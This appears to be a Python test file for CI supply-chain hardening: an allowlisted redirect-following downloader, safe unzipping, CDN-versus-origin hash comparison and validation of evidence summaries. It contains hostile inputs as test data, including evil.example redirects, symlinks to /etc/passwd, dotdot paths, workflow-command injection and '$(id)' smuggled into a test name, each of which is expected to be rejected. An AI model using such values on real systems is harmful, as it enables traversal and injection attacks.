        ok = Opener({CFT: b"zipbytes"}, routes={self.URL: (302, {"Location": MID}, b""), MID: (307, {"Location": CFT}, b"")})
        path, digest, n, final = FB.download(self.URL, HOSTS, ok); self.assertEqual(final, CFT)
        self.assertEqual(ok.calls, [self.URL, MID, CFT], "multi-hop chain within the allowlist"); self.assertEqual(digest, hashlib.sha256(b"zipbytes").hexdigest())
        rel = Opener({MID: b"x"}, routes={self.URL: (301, {"Location": "/builds/cft/147.0.7727.15/linux64/chrome-linux64.zip"}, b"")})
        self.assertEqual(FB.download(self.URL, HOSTS, rel)[2], 1); self.assertEqual(rel.calls, [self.URL, MID], "relative Location resolved, then validated")
        bad = {"other host": "https://evil.example/builds/x.zip", "downgrade": "http://cdn.playwright.dev/builds/x.zip",
               "other path on an allowed host": "https://storage.googleapis.com/other-bucket/x.zip", "userinfo": "https://u:p@cdn.playwright.dev/builds/x",
               "port": "https://cdn.playwright.dev:8443/builds/x", "query": "https://cdn.playwright.dev/builds/x?y=1", "fragment": "https://cdn.playwright.dev/builds/x#f",
               "dotdot": "https://cdn.playwright.dev/builds/../x", "encoded dotdot": "https://cdn.playwright.dev/builds/%2e%2e/x",
               "encoded slash": "https://cdn.playwright.dev/builds%2fx", "malformed IPv6": "https://[::1/builds/x", "scheme-relative to other host": "//evil.example/builds/x",
               "javascript": "javascript:alert(1)", "data": "data:text/plain,x", "spaces": "https://cdn.playwright.dev/builds/a b", "control char": "https://cdn.playwright.dev/builds/a\x00",
               "unicode host": "https://cdn.playwrıght.dev/builds/x", "empty": ""}
        for why, loc in bad.items():
            op = Opener({}, routes={self.URL: (302, {"Location": loc}, b"")})
            with self.assertRaises(FB.Bad, msg=why) as c: FB.download(self.URL, HOSTS, op)
            self.assertEqual(c.exception.code, 1, why); self.assertEqual(op.calls, [self.URL], "%s: rejected target never contacted" % why)
        # rejected at an INTERMEDIATE hop of a multi-hop chain
        op = Opener({}, routes={self.URL: (302, {"Location": MID}, b""), MID: (302, {"Location": "https://evil.example/x.zip"}, b"")})
        with self.assertRaises(FB.Bad): FB.download(self.URL, HOSTS, op)
        self.assertEqual(op.calls, [self.URL, MID])
        # no Location, too many hops, non-200 final, first URL itself not allowed
        with self.assertRaises(FB.Bad): FB.download(self.URL, HOSTS, Opener({}, routes={self.URL: (302, {}, b"")}))
        loop = Opener({}, routes={self.URL: (302, {"Location": MID}, b""), MID: (302, {"Location": self.URL}, b"")})
        with self.assertRaises(FB.Bad) as c: FB.download(self.URL, HOSTS, loop)
        self.assertEqual(len(loop.calls), FB.MAX_REDIRECTS + 1)
        with self.assertRaises(FB.Bad): FB.download(self.URL, HOSTS, Opener({}, routes={self.URL: (404, {}, b"")}))
        first = Opener({})
        with self.assertRaises(FB.Bad): FB.download("https://evil.example/x.zip", HOSTS, first)
        self.assertEqual(first.calls, [])
    def test_default_transport_never_follows(self):
        src = open(os.path.join(CI, "fetch_binaries.py")).read()
        self.assertNotIn("urllib.request", src); self.assertIn("http.client.HTTPSConnection", src); self.assertIn("ssl.create_default_context()", src)
    def test_unsafe_archives(self):
        cases = {"symlink": [("chrome", b"/etc/passwd", stat.S_IFLNK | 0o777)], "absolute": [("/etc/x", b"x", stat.S_IFREG | 0o644)],
                 "dotdot": [("a/../../x", b"x", stat.S_IFREG | 0o644)], "duplicate": [("a", b"x", stat.S_IFREG | 0o644), ("a", b"y", stat.S_IFREG | 0o644)],
                 "device": [("d", b"", stat.S_IFCHR | 0o644)], "backslash": [("a\\b", b"x", stat.S_IFREG | 0o644)]}
        for why, ents in cases.items():
            z = zipbytes(ents); p = os.path.join(tempfile.mkdtemp(), "z.zip"); open(p, "wb").write(z)
            with self.assertRaises(FB.Bad, msg=why): FB.safe_unzip(p, os.path.join(tempfile.mkdtemp(), "d"))
        with mock.patch.object(FB, "MAX_FILES", 1):
            z = zipbytes([("a", b"x", stat.S_IFREG | 0o644), ("b", b"y", stat.S_IFREG | 0o644)]); p = os.path.join(tempfile.mkdtemp(), "z.zip"); open(p, "wb").write(z)
            with self.assertRaises(FB.Bad): FB.safe_unzip(p, os.path.join(tempfile.mkdtemp(), "d"))
    def test_dest_patterns(self):
        z, j = b"z", b"j"
        for dest in ("../.ssh/x", ".cache/ms-playwright/../../x-1", "/abs/chromium-1", ".cache/other/chromium-1"):
            e = self.entries(z, j); e[0]["dest"] = dest
            with self.assertRaises(FB.Bad, msg=dest): FB.check_entry(e[0], HOSTS)

class OptionB(unittest.TestCase):
    """Revision 27: Chromium from Google's origin vs the Playwright CDN; hashes and sizes only, fail closed."""
    VER = "147.0.7727.15"
    CDN = "https://cdn.playwright.dev/builds/cft/%s/linux64/chrome-linux64.zip" % VER
    HS = "https://cdn.playwright.dev/builds/cft/%s/linux64/chrome-headless-shell-linux64.zip" % VER
    ORIG = "https://storage.googleapis.com/chrome-for-testing-public/%s/linux64/chrome-linux64.zip" % VER
    HSO = "https://storage.googleapis.com/chrome-for-testing-public/%s/linux64/chrome-headless-shell-linux64.zip" % VER
    def cand(self, url, data, name="chromium"):
        return {"name": name, "kind": "zip", "url": url, "dest": ".cache/ms-playwright/chromium-1217", "sha256": hashlib.sha256(data).hexdigest(),
                "size": len(data), "provenance": {"type": "none", "risk_acceptance": None}}
    def test_origin_pair(self):
        self.assertEqual(FB.origin_pair(self.CDN), (self.VER, "linux64", "chrome-linux64.zip", self.ORIG))
        self.assertEqual(FB.origin_pair(self.CDN.replace("/builds/", "/dbazure/download/playwright/builds/"))[3], self.ORIG)
        for bad in ("https://cdn.playwright.dev/builds/chromium/1217/chromium-linux.zip", self.CDN.replace("linux64", "mac-arm64"),
                    self.CDN.replace("chrome-linux64.zip", "chromedriver-linux64.zip"), self.CDN.replace(self.VER, "147.0"), "https://evil.example/" + self.VER, ""):
            with self.assertRaises(FB.Bad, msg=bad): FB.origin_pair(bad)
        with self.assertRaises(FB.Bad): FB.origin_pair(self.CDN, expect_version="148.0.0.1")
    def test_match_independent(self):
        z, h = b"chrome-zip", b"shell-zip"; op = Opener({self.CDN: z, self.ORIG: z, self.HS: h, self.HSO: h})
        res, out = quiet(FB.compare, [self.cand(self.CDN, z), self.cand(self.HS, h, "chromium-headless-shell"), {"name": "database-emulator", "url": "x"}], HOSTS, requester=op)
        self.assertEqual([r["asset"] for r in res], ["chrome-linux64.zip", "chrome-headless-shell-linux64.zip"])
        self.assertTrue(all(r["match"] and r["independent_paths"] for r in res)); self.assertIn("MATCH", out)
        self.assertEqual(op.calls, [self.ORIG, self.CDN, self.HSO, self.HS], "only the two validated URLs per asset; nothing executed")
    def test_common_origin_is_reported(self):
        z = b"chrome-zip"; op = Opener({self.ORIG: z}, routes={self.CDN: (302, {"Location": self.ORIG}, b"")})
        res, out = quiet(FB.compare, [self.cand(self.CDN, z)], HOSTS, requester=op)
        self.assertTrue(res[0]["match"]); self.assertFalse(res[0]["independent_paths"]); self.assertIn("COMMON ORIGIN", out)
    def test_fail_closed(self):
        z = b"chrome-zip"
        cases = {"origin differs": ({self.CDN: z, self.ORIG: z + b"x"}, self.cand(self.CDN, z)),
                 "CDN differs from the candidate": ({self.CDN: z + b"x", self.ORIG: z + b"x"}, self.cand(self.CDN, z)),
                 "candidate size forged": ({self.CDN: z, self.ORIG: z}, dict(self.cand(self.CDN, z), size=99)),
                 "not comparable": ({}, self.cand("https://cdn.playwright.dev/builds/chromium/1217/chromium-linux.zip", z))}
        for why, (blobs, c) in cases.items():
            with self.assertRaises(FB.Bad, msg=why) as e: quiet(FB.compare, [c], HOSTS, requester=Opener(blobs))
            self.assertEqual(e.exception.code, 1, why)
        with self.assertRaises(FB.Bad): FB.compare([{"name": "database-emulator", "url": "x"}], HOSTS, requester=Opener({}))
        mixed = [self.cand(self.CDN, z), self.cand(self.HS.replace(self.VER, "148.0.7778.1"), b"h", "chromium-headless-shell")]
        op = Opener({self.CDN: z, self.ORIG: z, mixed[1]["url"]: b"h", FB.origin_pair(mixed[1]["url"])[3]: b"h"})
        with self.assertRaises(FB.Bad): quiet(FB.compare, mixed, HOSTS, requester=op)
        bad = Opener({self.CDN: z}, routes={self.ORIG: (302, {"Location": "https://evil.example/x.zip"}, b"")})
        with self.assertRaises(FB.Bad): quiet(FB.compare, [self.cand(self.CDN, z)], HOSTS, requester=bad)
        self.assertEqual(bad.calls, [self.ORIG], "an unapproved redirect from the origin is never followed")
    def test_workflow_step(self):
        st = steps("emulator-deps-prepare.yml"); runs = [s.get("run", "") for s in st]
        i = next(i for i, r in enumerate(runs) if "fetch_binaries.py compare" in r)
        self.assertIn("ci_run.sh online compare ", runs[i]); self.assertGreater(i, next(i for i, r in enumerate(runs) if "fetch_binaries.py candidates" in r))
        self.assertLess(i, next(i for i, s in enumerate(st) if s.get("id") == "collect"))
        self.assertNotIn("compare", "".join(s.get("run", "") for s in steps("emulator-tests.yml")), "comparison only in the prepare workflow")

class Runner(unittest.TestCase):
    DRY = """browser: chromium version 140.0.7339.16
  Install location:    /home/darts-test/.cache/ms-playwright/chromium-1187
  Download url:        https://cdn.playwright.dev/builds/chromium/1187/chromium-linux.zip
  Download fallback 1: https://playwright.download.prss.microsoft.com/builds/chromium/1187/chromium-linux.zip
browser: chromium-headless-shell version 140.0.7339.16
  Install location:    /home/darts-test/.cache/ms-playwright/chromium_headless_shell-1187
  Download url:        https://cdn.playwright.dev/builds/chromium/1187/chromium-headless-shell-linux.zip
browser: ffmpeg
  Install location:    /home/darts-test/.cache/ms-playwright/ffmpeg-1011
  Download url:        https://cdn.playwright.dev/builds/ffmpeg/1011/ffmpeg-linux.zip
"""
    def test_parse_dry_run(self):
        out = ER.parse_dry_run(self.DRY, "/home/darts-test")
        self.assertEqual([(e["name"], e["dest"]) for e in out], [("chromium", ".cache/ms-playwright/chromium-1187"), ("chromium-headless-shell", ".cache/ms-playwright/chromium_headless_shell-1187")])
        for e in out:
            FB.check_entry(dict(e, sha256=None, size=None), HOSTS, need_hash=False)
            self.assertEqual(e["provenance"], {"type": "none", "risk_acceptance": None}, "Chromium: no authenticated upstream checksum")
        with self.assertRaises(ER.Stop): ER.parse_dry_run(self.DRY.replace("/home/darts-test/.cache", "/home/runner/.cache"), "/home/darts-test")
        with self.assertRaises(ER.Stop): ER.parse_dry_run("nothing here", "/home/darts-test")
    def test_emulator_entry_missing(self):
        with self.assertRaises(ER.Stop): ER.emulator_entry(tempfile.mkdtemp())
    def test_safe_name_and_counts(self):
        self.assertEqual(ER.safe_name("::set-output name=x::y"), "set-output name=x::y")
        self.assertNotIn("\x1b", ER.safe_name("not ok 3 - S2 \x1b[31mred"))
        self.assertTrue(EP.SAFE_NAME.match(ER.safe_name("not ok 3 - S2 <script>`$(id)`")))
        self.assertLessEqual(len(ER.safe_name("x" * 500)), 120)
        self.assertEqual(ER.counts("# pass 5\n# fail 0\nTOTAL 3/3 PASS\nTOTAL 2/4 PASS\n"), {"pass": 5, "fail": 0, "totals": 2, "totals_ok": 1})
    def test_pins_agree(self):
        self.assertEqual(ER.R0_PINNED, LR.R0_PINNED); self.assertEqual(ER.RT_PINNED, LR.PINNED); self.assertEqual(ER.NPM_CI[:3], ["npm", "ci", "--ignore-scripts"])
    def test_no_online_package_code(self):
        src = open(os.path.join(CI, "emulator_runner.py")).read()
        self.assertNotIn('"playwright", "install", "chromium"', src); self.assertNotIn("setup:emulators", src)
        self.assertIn('"--dry-run"', src)
    def test_requirements(self):
        d = tempfile.mkdtemp()
        for n in ("playwright-1.59.0-py3-none-manylinux1_x86_64.whl", "greenlet-3.2.4-cp312-cp312-manylinux_2_24_x86_64.whl"): open(os.path.join(d, n), "wb").write(n.encode())
        req = ER.requirements_from_wheels(d); self.assertEqual(ER.check_requirements("\n".join(req), "1.59.0"), [])
        open(os.path.join(d, "pyee-13.0.0.tar.gz"), "wb").write(b"x")
        with self.assertRaises(ER.Stop): ER.requirements_from_wheels(d)
        h = " --hash=sha256:" + "a" * 64
        for bad in ("playwright==1.59.0", "playwright>=1.59.0" + h, "playwright==1.58.0" + h, "x==1" + h):
            self.assertTrue(ER.check_requirements(bad, "1.59.0"), bad)

class Collect(unittest.TestCase):
    def work(self):
        w = tempfile.mkdtemp(); os.makedirs(os.path.join(w, "logs")); return w
    def run_c(self, w, kind="tests"):
        rc, out = quiet(EC.main, [kind, w]); self.assertEqual(rc, 0); return json.loads(out)
    def test_good(self):
        w = self.work(); open(os.path.join(w, "logs", "summary.json"), "w").write("[]")
        b = self.run_c(w); self.assertEqual(list(b["files"]), ["logs/summary.json"]); self.assertEqual(b["rejected"], {})
    def test_adversarial(self):
        cases = {}
        def symlink(w): os.symlink("/etc/passwd", os.path.join(w, "logs", "summary.json"))
        def hardlink(w):
            t = os.path.join(w, "other"); open(t, "w").write("[]"); os.link(t, os.path.join(w, "logs", "summary.json"))
        def fifo(w): os.mkfifo(os.path.join(w, "logs", "summary.json"))
        def big(w): open(os.path.join(w, "logs", "summary.json"), "w").write("x" * (256 * 1024 + 1))
        def badutf(w): open(os.path.join(w, "logs", "summary.json"), "wb").write(b"\xff\xfe[]")
        def nul(w): open(os.path.join(w, "logs", "summary.json"), "w").write("[]\x00")
        def dirlink(w):
            os.rmdir(os.path.join(w, "logs")); real = tempfile.mkdtemp(); open(os.path.join(real, "summary.json"), "w").write("[]"); os.symlink(real, os.path.join(w, "logs"))
        def missing(w): pass
        for why, f in (("symlink", symlink), ("hardlink", hardlink), ("fifo", fifo), ("oversize", big), ("not UTF-8", badutf), ("NUL", nul),
                       ("symlinked ancestor", dirlink), ("missing", missing)):
            w = self.work(); f(w); b = self.run_c(w)
            self.assertEqual(b["files"], {}, why); self.assertIn("logs/summary.json", b["rejected"], why)
    def test_only_allowlist_read(self):
        w = self.work(); open(os.path.join(w, "logs", "summary.json"), "w").write("[]"); open(os.path.join(w, "logs", "r0-rules.log"), "w").write("raw")
        self.assertEqual(set(self.run_c(w)["files"]), {"logs/summary.json"})

def summary(**kw):
    e = {"step": "r0-rules", "exit": 0, "verdict": "PASS", "why": [], "counts": {"pass": 5, "fail": 0}, "first_fail": ""}; e.update(kw); return [e]
def lockfile(extra_entry=None, deprecated=None):
    pk = {"": {"name": "x", "devDependencies": dict(LR.PINNED)}}
    for n, v in LR.PINNED.items():
        pk["node_modules/" + n] = {"version": v, "resolved": "https://registry.npmjs.org/%s/-/%s-%s.tgz" % (n, n.split("/")[-1], v), "integrity": sri(n), "dev": True}
    if extra_entry: pk["node_modules/firebase"].update(extra_entry)
    return json.dumps({"name": "x", "lockfileVersion": 3, "requires": True, "packages": pk})
def bundle(kind, files, rejected=None):
    return json.dumps({"kind": kind, "files": {k: base64.b64encode(v.encode()).decode() for k, v in files.items()}, "rejected": rejected or {}}).encode()

CMP_OK = {"asset": "chrome-linux64.zip", "cft_version": "147.0.7727.15", "platform": "linux64",
          "cdn_url": "https://cdn.playwright.dev/builds/cft/147.0.7727.15/linux64/chrome-linux64.zip",
          "cdn_final_url": "https://cdn.playwright.dev/builds/cft/147.0.7727.15/linux64/chrome-linux64.zip", "cdn_sha256": "a" * 64, "cdn_size": 9,
          "origin_url": "https://storage.googleapis.com/chrome-for-testing-public/147.0.7727.15/linux64/chrome-linux64.zip",
          "origin_final_url": "https://storage.googleapis.com/chrome-for-testing-public/147.0.7727.15/linux64/chrome-linux64.zip",
          "origin_sha256": "a" * 64, "origin_size": 9, "candidate_sha256": "a" * 64, "candidate_size": 9, "match": True, "independent_paths": True}

def runstatus(kind, **over):
    st = {n: {"rc": 0, "clean": True} for n in EP.WORKLOAD_STEPS[kind]}
    for k, v in over.items(): st[k] = v
    p = os.path.join(tempfile.mkdtemp(), "rs.json"); json.dump({"steps": st}, open(p, "w")); return p
def counts_for(step, ok=True):
    if step in EP.NODE_STEPS: return {"pass": 5, "fail": 0} if ok else {"pass": 4, "fail": 1}
    if step in EP.TOTALS_STEPS:
        n = EP.TOTALS_STEPS[step]; return {"totals": n, "totals_ok": n if ok else n - 1}
    return {}
def entry(step, verdict="PASS"):
    if verdict == "PASS": return {"step": step, "exit": 0, "verdict": "PASS", "why": [], "counts": counts_for(step), "first_fail": ""}
    if verdict == "INFO": return {"step": step, "exit": 0, "verdict": "INFO", "why": ["no positive audit summary (informational)"], "counts": {}, "first_fail": ""}
    return {"step": step, "exit": 1, "verdict": "FAIL", "why": ["exit 1"], "counts": counts_for(step, ok=False), "first_fail": ""}
def full_summary(**verdicts):
    """A summary the trusted runner could produce: the run order, stopping after the first FAIL."""
    out = []
    for g in EP.ORDER:
        v = verdicts.get(g, "INFO" if g == "r0-audits" else "PASS")
        out.append(entry(g, v))
        if v == "FAIL": break
    return out

class SummaryConsistency(unittest.TestCase):
    """Revision 29: evidence_publish rejects summaries the trusted runner could not have produced."""
    def bad(self, summ, why):
        with self.assertRaises(EP.Reject, msg=why): EP.v_summary(json.dumps(summ), "tests")
    def test_valid(self):
        for summ in (full_summary(), full_summary(**{"r0-audits": "PASS"}), full_summary(**{"r0-rules": "FAIL"}), full_summary()[:4], [],
                     full_summary(**{"r0-phase4": "FAIL"}), full_summary(**{"r0-audits": "FAIL"}), full_summary(**{"p3-transitional": "FAIL"})):
            self.assertEqual(len(EP.v_summary(json.dumps(summ), "tests")), len(summ))
        stop = dict(entry("r0-phase3", "FAIL"), exit=0, why=["stopped at a failed test"], first_fail="FAIL F2 join", counts={"totals": 0})
        stop["counts"] = {}
        EP.v_summary(json.dumps(full_summary()[:3] + [stop]), "tests")          # stopped at the first failure: legitimate
        afail = dict(entry("r0-audits", "FAIL"), exit=0, why=["failure text"], counts={})
        EP.v_summary(json.dumps(full_summary()[:8] + [afail]), "tests")
    def test_duplicates_order_and_after_fail(self):
        f = full_summary()
        self.bad(f + [entry("p3-transitional")], "duplicate / too long")
        self.bad(f[:3] + [f[2]], "duplicate step")
        self.bad([f[1], f[0]] + f[2:], "out of order")
        self.bad(f[1:], "does not start with r0-rules")
        self.bad([entry("r0-rules", "FAIL")] + f[1:3], "entries after a FAIL")
        self.bad(f[:2] + f[3:5], "a step skipped")
    def test_pass_info_with_nonzero_exit(self):
        f = full_summary()
        self.bad([dict(f[0], exit=1)], "PASS with exit 1")
        self.bad(f[:8] + [dict(f[8], exit=2)], "INFO with exit 2")
        self.bad([dict(f[0], first_fail="not ok 3 - x")], "PASS with a failing test name")
    def test_counts_against_runner_requirements(self):
        f = full_summary()
        self.bad([dict(f[0], counts={"pass": 0, "fail": 0})], "node PASS with zero passed")
        self.bad([dict(f[0], counts={"pass": 5, "fail": 1})], "node PASS with failures")
        self.bad([dict(f[0], counts={"pass": 5})], "node PASS without a fail count")
        self.bad([dict(f[0], counts={"pass": 5, "fail": 0, "totals": 1, "totals_ok": 1})], "node PASS with client totals")
        i = EP.ORDER.index("r0-phase4")
        self.bad(f[:i] + [dict(f[i], counts={"totals": 1, "totals_ok": 1})], "phase4 needs 3 TOTAL lines")
        self.bad(f[:i] + [dict(f[i], counts={"totals": 3, "totals_ok": 2})], "partial TOTAL")
        self.bad(f[:2] + [dict(f[2], counts={"totals_ok": 1})], "totals_ok without totals")
        self.bad(f[:2] + [dict(f[2], counts={"totals": 1, "totals_ok": 2})], "more ok than totals")
        self.bad(f[:8] + [dict(f[8], counts={"fail": 3})], "INFO audits with failures")
    def test_fail_consistency(self):
        good_counts_fail = dict(entry("r0-rules", "PASS"), verdict="FAIL", why=["no positive `# pass` summary"], exit=0)
        self.bad([good_counts_fail], "FAIL with exit 0, no failing test and fully positive counts")
        self.bad([dict(entry("r0-rules", "FAIL"), why=["exit 2"])], "reason contradicts exit")
        self.bad([dict(entry("r0-rules", "FAIL"), exit=0, why=["exit 1"])], "exit reason but exit 0")
        self.bad([dict(entry("r0-rules", "FAIL"), why=["exit 1", "stopped at a failed test"])], "stopped without a failing test name")
        self.bad([dict(entry("r0-rules", "FAIL"), exit=3)], "exit not stated")
        self.bad([dict(entry("r0-rules", "FAIL"), why=["exit 1", "exit 1"])], "duplicate reasons")
    def test_classification_uses_order(self):
        rs = {"steps": {n: {"rc": 0, "clean": True} for n in EP.WORKLOAD_STEPS["tests"]}}
        self.assertEqual(EP.classify("tests", rs, full_summary(), True)[0], "PASS")
        self.assertEqual(EP.classify("tests", rs, full_summary()[:-1], True)[0], "DIAGNOSTIC")
        self.assertEqual(EP.classify("tests", rs, full_summary(**{"r0-audits": "FAIL"}), True)[0], "DIAGNOSTIC")
    def test_round_trip_with_the_runner_itself(self):
        """Entries built exactly as emulator_runner.mode_tests records them are accepted; no hand-made shapes."""
        def rec(step, rc, text, first, audit=False, judge=None):
            if audit: verdict, why = ER.judge_audit(rc, text, first)
            else:
                why = judge(rc, text, first); verdict = "PASS" if not why else "FAIL"
            return {"step": step, "exit": max(-255, min(255, rc)), "verdict": verdict, "why": why, "counts": ER.counts(text),
                    "first_fail": ER.safe_name(first) if first else ""}
        node_ok = "TAP version 13\nok 1 - a\n# tests 5\n# pass 5\n# fail 0\n"
        summ = [rec("r0-rules", 0, node_ok, None, judge=ER.judge_node)]
        for name, n in ER.SUITES:
            if n is None: summ.append(rec("r0-audits", 0, "main screens: 40\nlow-contrast element kinds: 3\n", None, audit=True)); continue
            summ.append(rec("r0-" + name, 0, "".join("TOTAL 7/7 PASS\n" for _ in range(n)), None, judge=lambda rc, t, f, e=n: ER.judge_totals(rc, t, f, e)))
        summ += [rec("p3-final", 0, node_ok, None, judge=ER.judge_node), rec("p3-transitional", 0, node_ok, None, judge=ER.judge_node)]
        EP.v_summary(json.dumps(summ), "tests")
        rs = {"steps": {x: {"rc": 0, "clean": True} for x in EP.WORKLOAD_STEPS["tests"]}}
        self.assertEqual(EP.classify("tests", rs, summ, True)[0], "PASS")
        # failures as the runner records them
        stopped = rec("r0-rules", -15, "ok 1 - a\nnot ok 2 - S3 owner check\n", "not ok 2 - S3 owner check", judge=ER.judge_node)
        EP.v_summary(json.dumps([stopped]), "tests")
        crashed = rec("r0-rules", 1, "Error: emulator failed to start\n", None, judge=ER.judge_node)
        EP.v_summary(json.dumps([crashed]), "tests")
        partial = rec("r0-compat", 1, "FAIL F2 x\nTOTAL 3/4 PASS\n", None, judge=lambda rc, t, f: ER.judge_totals(rc, t, f, 1))
        EP.v_summary(json.dumps(summ[:1] + [partial]), "tests")
        audit_fail = rec("r0-audits", 0, "Traceback (most recent call last)\n", None, audit=True)
        EP.v_summary(json.dumps(summ[:8] + [audit_fail]), "tests")
    def test_order_from_trusted_runner(self):
        self.assertEqual(EP.ORDER, ["r0-rules"] + ["r0-" + n for n, _ in ER.SUITES] + ["p3-final", "p3-transitional"])
        self.assertEqual(EP.TOTALS_STEPS, {"r0-" + n: e for n, e in ER.SUITES if e is not None})

class EvidenceClass(unittest.TestCase):
    """Revision 28: PASS needs a successful run, verified cleanup and a complete summary; failed runs are DIAGNOSTIC;
    timed-out or interrupted runs are excluded (nothing published)."""
    def run_main(self, kind, files, status_path, rejected=None):
        b = os.path.join(tempfile.mkdtemp(), "b.json"); open(b, "wb").write(bundle(kind, files, rejected))
        out, co = os.path.join(tempfile.mkdtemp(), "ev"), os.path.join(tempfile.mkdtemp(), "gho")
        rc, text = quiet(EP.main, [kind, b, out, "--run-status", status_path, "--class-out", co])
        cls = open(co).read() if os.path.exists(co) else ""
        st = json.load(open(os.path.join(out, "status.json"))) if os.path.exists(os.path.join(out, "status.json")) else None
        return rc, text, cls, st, out
    def test_pass(self):
        rc, text, cls, st, _ = self.run_main("tests", {"logs/summary.json": json.dumps(full_summary())}, runstatus("tests"))
        self.assertEqual((rc, cls), (0, "class=pass\n")); self.assertEqual(st["evidence_class"], "PASS")
        self.assertTrue(st["audits"].startswith("informational"), "INFO audits are never passing evidence")
        rc, text, cls, st, _ = self.run_main("tests", {"logs/summary.json": json.dumps(full_summary(**{"r0-audits": "PASS"}))}, runstatus("tests"))
        self.assertEqual(st["audits"], "pass (positive audit summary)")
    def test_diagnostic(self):
        cases = {"workload failed": ({"logs/summary.json": json.dumps(full_summary(**{"r0-phase3": "FAIL"}))}, runstatus("tests", tests={"rc": 1, "clean": True})),
                 "step did not complete": ({"logs/summary.json": json.dumps(full_summary())}, runstatus("tests", binaries={"rc": None, "clean": False})),
                 "deps failed": ({"logs/summary.json": json.dumps(full_summary())}, runstatus("tests", deps={"rc": 2, "clean": True})),
                 "cleanup unverified": ({"logs/summary.json": json.dumps(full_summary())}, runstatus("tests", tests={"rc": 0, "clean": False})),
                 "summary incomplete": ({"logs/summary.json": json.dumps(full_summary()[:5])}, runstatus("tests")),
                 "workload exit 0 but a gating FAIL recorded": ({"logs/summary.json": json.dumps(full_summary(**{"p3-final": "FAIL"}))}, runstatus("tests")),
                 "legitimate partial summary (runner stopped at first FAIL)": ({"logs/summary.json": json.dumps(full_summary(**{"r0-phase2": "FAIL"}))}, runstatus("tests", tests={"rc": 1, "clean": True})),
                 "audits FAIL": ({"logs/summary.json": json.dumps(full_summary(**{"r0-audits": "FAIL"}))}, runstatus("tests"))}
        for why, (files, rs) in cases.items():
            rc, text, cls, st, _ = self.run_main("tests", files, rs)
            self.assertEqual((rc, cls), (0, "class=diagnostic\n"), why)
            self.assertEqual(st["evidence_class"], "DIAGNOSTIC - NOT ACCEPTABLE AS PASSING EVIDENCE", why); self.assertTrue(st["reasons"], why)
        rc, text, cls, st, _ = self.run_main("tests", {}, runstatus("tests", tests={"rc": 1, "clean": True}), rejected={"logs/summary.json": "missing"})
        self.assertEqual(cls, "class=diagnostic\n", "a failed run without a summary is still DIAGNOSTIC, never PASS")
    def test_excluded(self):
        for rc_ in (124, 3, 137):
            rc, text, cls, st, out = self.run_main("tests", {"logs/summary.json": json.dumps(full_summary())}, runstatus("tests", tests={"rc": rc_, "clean": True}))
            self.assertEqual(rc, 1); self.assertEqual(cls, ""); self.assertIn("EXCLUDED", text); self.assertFalse(os.path.exists(out), "nothing written")
    def test_bad_run_status(self):
        for bad in ({}, {"steps": {"deps": {"rc": 0, "clean": True}}}, {"steps": {n: {"rc": "0", "clean": True} for n in EP.WORKLOAD_STEPS["tests"]}}):
            p = os.path.join(tempfile.mkdtemp(), "rs.json"); json.dump(bad, open(p, "w"))
            self.assertEqual(self.run_main("tests", {"logs/summary.json": json.dumps(full_summary())}, p)[0], 1)
    def test_hostile_rejection_still_blocks(self):
        rc, text, cls, st, _ = self.run_main("tests", {}, runstatus("tests"), rejected={"logs/summary.json": "hard-linked"})
        self.assertEqual((rc, cls), (1, ""))
    def test_summary_info_rules(self):
        for bad in (full_summary(**{"r0-phase2": "INFO"}), [dict(full_summary()[-1], why=["exit 1"])]):
            with self.assertRaises(EP.Reject): EP.v_summary(json.dumps(bad), "tests")
    def test_judge_audit(self):
        ok = "AUDIT a11y PASS checked=12 violations=0\nAUDIT contrast PASS checked=40 violations=0\n"
        self.assertEqual(ER.judge_audit(0, ok, None), ("PASS", []))
        self.assertEqual(ER.judge_audit(0, "main screens: 40\nlow-contrast element kinds: 3\n", None)[0], "INFO")
        self.assertEqual(ER.judge_audit(0, ok.splitlines()[0] + "\n", None)[0], "INFO", "both audits need a positive summary")
        self.assertEqual(ER.judge_audit(0, "AUDIT a11y PASS checked=0 violations=0\nAUDIT contrast PASS checked=1 violations=0\n", None)[0], "INFO", "zero checked is not positive")
        self.assertEqual(ER.judge_audit(1, ok, None)[0], "FAIL"); self.assertEqual(ER.judge_audit(0, ok + "Traceback (most recent call last)\n", None)[0], "FAIL")
        self.assertEqual(ER.judge_audit(0, ok, "FAIL x")[0], "FAIL")
    def test_run_status_reader(self):
        d = tempfile.mkdtemp()
        open(os.path.join(d, "deps.status"), "w").write("0\n"); open(os.path.join(d, "deps.clean"), "w").close()
        open(os.path.join(d, "tests.status"), "w").write("garbage")
        rs = CV.run_status(["deps", "binaries", "tests"], d)["steps"]
        self.assertEqual(rs, {"deps": {"rc": 0, "clean": True}, "binaries": {"rc": None, "clean": False}, "tests": {"rc": None, "clean": False}})
    def test_ci_run_records_status_after_cleanup(self):
        s = open(os.path.join(CI, "ci_run.sh")).read()
        self.assertLess(s.index('cleanup_marker "$MARK"; local c=$?'), s.index('> "$S/$NAME.status"'))
        self.assertIn('"$S/$NAME.status"; do', s)

class Publish(unittest.TestCase):
    PIN = {"r0": LR.PINNED, "rules-tests": LR.PINNED}
    def pub(self, kind, raw):
        out = os.path.join(tempfile.mkdtemp(), "ev"); return EP.publish(kind, raw, out, self.PIN), out
    def test_good_tests(self):
        (res, bad), out = self.pub("tests", bundle("tests", {"logs/summary.json": json.dumps(summary())}))
        self.assertEqual(bad, 0); self.assertEqual(os.listdir(out), ["summary.json"])
    def test_summary_tampering_rejected(self):
        for why, s in {"free-text why": summary(verdict="FAIL", why=["see https://evil"], exit=1), "unknown step": summary(step="r0-evil"),
                       "workflow command": summary(verdict="FAIL", why=["exit 1"], exit=1, first_fail="::set-env name=X::y"),
                       "extra key": [dict(summary()[0], note="x")], "inconsistent": summary(verdict="PASS", why=["exit 1"]),
                       "bool exit": summary(exit=True), "string count": summary(counts={"pass": "5"}), "html": summary(verdict="FAIL", why=["exit 1"], exit=1, first_fail="<img src=x>")}.items():
            (res, bad), _ = self.pub("tests", bundle("tests", {"logs/summary.json": json.dumps(s)}))
            self.assertEqual(bad, 1, why)
    def test_bundle_shape(self):
        for raw in (b"x" * 10, json.dumps({"kind": "tests", "files": {}, "rejected": {}}).encode(),
                    bundle("tests", {"logs/summary.json": "[]", "logs/r0-rules.log": "raw"}), bundle("prepare", {"logs/summary.json": "[]"}),
                    b"\xff" * 4):
            with self.assertRaises(EP.Reject): self.pub("tests", raw)
        with self.assertRaises(EP.Reject):
            with mock.patch.object(EP, "MAX_BUNDLE", 10): self.pub("tests", bundle("tests", {"logs/summary.json": "[]"}))
        bad = json.dumps({"kind": "tests", "files": {"logs/summary.json": "!!notbase64"}, "rejected": {}}).encode()
